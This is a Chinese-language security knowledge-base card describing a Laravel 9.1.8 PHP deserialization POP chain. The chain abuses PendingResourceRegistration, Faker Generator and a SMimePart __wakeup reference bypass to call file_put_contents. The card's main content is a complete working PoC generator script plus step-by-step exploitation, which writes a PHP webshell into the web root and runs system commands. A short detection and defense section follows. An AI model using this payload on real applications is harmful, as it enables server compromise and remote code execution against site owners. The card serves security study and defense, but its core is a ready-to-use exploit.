---
id: web-php-deserialization-laravel918-pendingresourceregistration-faker-file-put-contents
title: Laravel 9.1.8 POP 链：PendingResourceRegistration::__destruct 经 register 转 Faker Generator::__call 调 file_put_contents 写 WebShell，用 R 引用 + SMimePart::__wakeup 绕过 formatters 置空
type: scenario
domain: web
path: web/php/deserialization
technique: laravel918-pendingresourceregistration-faker-file-put-contents
aliases:
- Laravel 9.1.8 反序列化写文件
- PendingResourceRegistration __destruct register
- Faker Generator __call register
- file_put_contents 写马
- SMimePart wakeup 绕过写文件
tags:
- php
- laravel
- faker
- symfony
- deserialization
- pop-chain
- wakeup-bypass
- r-reference
- file-write
- webshell
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: Laravel 9.1.8
verification:
  verified_by: verifier-V825
  verified_at: '2026-11-15T17:37:40+08:00'
  notes: 已对照原文 content.md 与18图核对：img17 PendingResourceRegistration 链利用 URL 且落地 1.php 内容为 <?php phpinfo();system('calc');?>；img18 访问 1.php 执行 phpinfo 与计算器；链 register→Faker::__call→file_put_contents 与 SMimePart/R:2 绕过同链3。核对中修正卡内 flags 取值解释：file_put_contents 第三参 8 是 FILE_APPEND（原写 LOCK_EX 有误），staging 与 knowledge 已同步改为 FILE_APPEND。未验证点：未本机复跑完整 PoC。
---

## 一句话结论

Laravel 9.1.8 的 `Illuminate\Routing\PendingResourceRegistration::__destruct()` 在 `registered=false` 时调用 `register()`，其中 `$this->registrar->register($this->name, $this->controller, $this->options)` 在 `registrar` 为 `Faker\Generator` 时转入 `__call('register', …)` → `call_user_func_array($this->getFormatter('register'), $arguments)`；令 `formatters['register']='file_put_contents'`、三个属性分别为目标路径/文件内容/`8`（`FILE_APPEND`，追加写入），析构即把任意内容写入任意可写文件，内容放 `<?php ... ?>` 即成 WebShell。`Generator::__wakeup()` 的置空用 R 引用 + `SMimePart::__wakeup` 反射写回对冲。

## 原理

- **入口**：`PendingResourceRegistration` 的属性 `registrar`、`name`、`controller`、`options`、`registered` 均可经反序列化控制。`__destruct()` 仅在 `!$this->registered` 时调用 `register()`；`register()` 先置 `registered=true`，再执行 `$this->registrar->register($this->name, $this->controller, $this->options)`。
- **转发**：`Faker\Generator` 没有 `register` 方法，触发 `__call('register', [$name, $controller, $options])` → `format()` → `call_user_func_array($this->getFormatter('register'), [$name, $controller, $options])`，即 `call_user_func_array('file_put_contents', [路径, 内容, 8])`——第三个参数 `$options=8` 是 `FILE_APPEND` 标志（追加写入），函数签名与参数顺序天然吻合，无需额外适配。
- **为什么能写码**：`file_put_contents` 不经过 JSON 或转义，`controller` 字符串原样落盘；`name` 指向 Web 目录下的 `.php` 文件即获得可执行 WebShell（原文写入内容为 `<?php phpinfo();system('calc');?>`，落地为 `1.php`）。
- **wakeup 阻塞与绕过**：`Faker\Generator::__wakeup()` 会把 `formatters` 置空。序列化时把 `Generator::$formatters` 的占位值替换为 `R:2`，使其与流中第一个属性值——放在最前的 Symfony `AbstractPart::$headers`——共享同一 zval；反序列化时嵌套的 `Generator::__wakeup` 先清空共享值，随后 `SMimePart::__wakeup()` 用反射把 `$this->_headers`（`['register' => 'file_put_contents']`）赋给 `headers`，通过引用同步恢复 `formatters`。之后 `PendingResourceRegistration` 析构时 `getFormatter('register')` 读到的是恢复后的 `file_put_contents`。
- **属性重排**：真实 `SMimePart` 的父类私有 `headers`（混淆名长 49 字节）序列化位置偏后，原文用 `preg_replace("/([^\{]*\{)(.*)(s:49.*)(\})/","\\1\\3\\2\\4", …)` 将其属性对移到流首，再用 `str_replace('i:9999','R:2')` 建立引用；这是 `R:2` 能指向 `headers` 值的前提。

## 触发条件

- 应用使用 Laravel 9.1.8，存在对攻击者可控数据调用 `unserialize()` 的入口。
- 依赖中存在带 `__call`/`format`/`getFormatter`/`__wakeup` 的 `Faker\Generator`，以及 Symfony Mime 的 `SMimePart`/`AbstractPart`。
- `PendingResourceRegistration` 可自动加载，未被 `allowed_classes` 白名单排除；PHP 进程对目标写入路径有权限，且 Web 服务器会解析写入的扩展名。

## 利用步骤

1. 确认版本与反序列化入口，确认 `Faker\Generator` 带置空 `formatters` 的 `__wakeup`。
2. 构造对象图：`SMimePart(_headers=['register'=>'file_put_contents'], h3rmesk1t=PendingResourceRegistration(registrar=Faker\Generator(formatters=9999), name='<web根>/1.php', controller='<?php phpinfo();system(\'calc\');?>', options=8, registered=false))`。
3. `serialize()` 后重排 `s:49…headers` 属性对到流首，`i:9999` 替换为 `R:2`，base64 编码提交。
4. 反序列化完成后 wakeup 恢复 `formatters`；脚本结束析构触发 `register → __call('register') → file_put_contents(路径, 内容, 8)`，写出 WebShell，访问执行。

## PoC

原文生成脚本（Laravel 9.1.8 / PHP 8.0 环境验证写出 `1.php` 并执行 `phpinfo()` 与 `system('calc')`）：

```php
<?php
namespace Faker {
    class Generator {
        protected $providers = [];
        protected $formatters = [];
        function __construct() {
            $this->formatters = 9999;                  // 占位，后面替换为 R:2
        }
    }
}
namespace Illuminate\Routing {
    class PendingResourceRegistration {
        protected $registrar;
        protected $name;
        protected $controller;
        protected $options = [];
        protected $registered = false;
        function __construct() {
            $this->registrar = new \Faker\Generator();
            $this->name = "C:/Tools/phpstudy_pro/WWW/laravel9/public/1.php"; // 目标路径
            $this->controller = "<?php phpinfo();system('calc');?>";          // 文件内容
            $this->options = 8;                                            // FILE_APPEND(8)
        }
    }
}
namespace Symfony\Component\Mime\Part {
    abstract class AbstractPart {
        private $headers = null;
    }
    class SMimePart extends AbstractPart {
        protected $_headers;
        public $h3rmesk1t;
        function __construct() {
            $this->_headers = ["register" => "file_put_contents"];
            $this->h3rmesk1t = new \Illuminate\Routing\PendingResourceRegistration();
        }
    }
}
namespace {
    $pop = new \Symfony\Component\Mime\Part\SMimePart();
    $ser = preg_replace("/([^\{]*\{)(.*)(s:49.*)(\})/", "\\1\\3\\2\\4", serialize($pop));
    echo base64_encode(str_replace("i:9999", "R:2", $ser));
}
```

落地文件内容即 `controller` 原文，不含 JSON 包装或转义。

## 变体与关联

- 同一入口可把 `file_put_contents` 换成其它三参函数名（`formatters['register']` 控制），如 `fwrite` 类；也可把 `controller` 换成其它 PHP 代码实现任意文件写入/覆盖。
- 绕过机制与 RCE 版本共享：[[web-php-deserialization-laravel918-pendingbroadcast-faker-smimepart-wakeup-reference-rce]]（同 SMimePart 反射写回，sink 为 `system`）。
- 与 Laravel 5.4 用 `CollectionConfigurator::__destruct` 写回的 Faker 链对比见 [[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]。
- 同版本另两条链：[[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]、[[web-php-deserialization-laravel918-guzzle-filecookiejar-save-file-write]]。

## 检测与防御

- 禁止对用户输入 `unserialize`；必须使用时用 `allowed_classes` 白名单封禁 `PendingResourceRegistration`、`Faker\Generator`、`SMimePart`。
- 审计：关注 `__destruct` 中转发到外部对象的 `register(`/`dispatch(` 调用、`__call → call_user_func_array → file_put_contents` 组合，以及 `__wakeup` 中的反射赋值。
- 检测：序列化串含 `PendingResourceRegistration`、`Faker\Generator`、`SMimePart`、`R:` 引用；Web 根目录异常新增 `.php` 文件；监控 `file_put_contents` 写脚本扩展名。
- 加固：升级依赖、Web 目录禁止运行时代写可执行文件、WAF 拦截序列化对象串。
